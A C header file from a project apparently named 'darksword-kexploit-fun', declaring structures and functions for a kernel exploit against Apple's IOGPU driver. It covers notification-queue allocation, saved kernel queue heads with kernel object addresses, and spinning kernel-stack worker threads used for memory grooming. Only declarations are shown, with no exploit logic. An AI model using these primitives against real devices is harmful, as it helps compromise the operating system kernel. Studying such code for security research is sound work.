//
//  IOGPU.h
//  darksword-kexploit-fun
//
//  Created by seo on 12/2/26.
//

#ifndef IOGPU_h
#define IOGPU_h

#include <stdio.h>
#include "../iokit.h"

// ref: https://github.com/alfiecg24/Titan/blob/bd962fd31c3e1cb87d4e2519d5b373f303ee9588/src/IOGPUDevice.h
struct IOGPU_create_notification_queue_input {
    uint64_t num_entries;
    uint64_t entry_size;
};

struct IOGPU_create_notificationqueue_output {
    uint64_t address;
    uint32_t id;
} __attribute__((aligned(8)));

struct IOSharedDataQueueSavedHead {
    uint64_t    IOSharedDataQueue_kobj;
    uint8_t     head[32];
    bool        seeded;
};

struct kstackWorker {
    _Atomic bool        keep_spinning;
    int                 park_fd;
    int                 release_fd;
    pthread_t           pthread;
    mach_port_t         thread_port;
    uint64_t            thread_kaddr;
    uint64_t            stack_kaddr;
    void                *stack_uaddr;
    void                (*spin_fn)(void *ctx);
    void                *spin_ctx;
};

struct WeirdTrickContext {
    uint64_t *kaddr;
    uint64_t *uaddr;
    struct IOSharedDataQueueSavedHead *saved;
    uint32_t saved_count;
    
    struct kstackWorker *workers;
    uint32_t worker_count;
};

io_connect_t IOGPU_init(void);
void IOGPU_exit(io_connect_t uc);
int kmem_alloc_data_via_iogpu_nq(void);
int kmem_alloc_data_via_iogpu_nq_restore(void);

#define IOGPU_KSTACK_COUNT          512
#define IOGPU_KSTACK_WORKERS        992

#endif /* IOGPU_h */

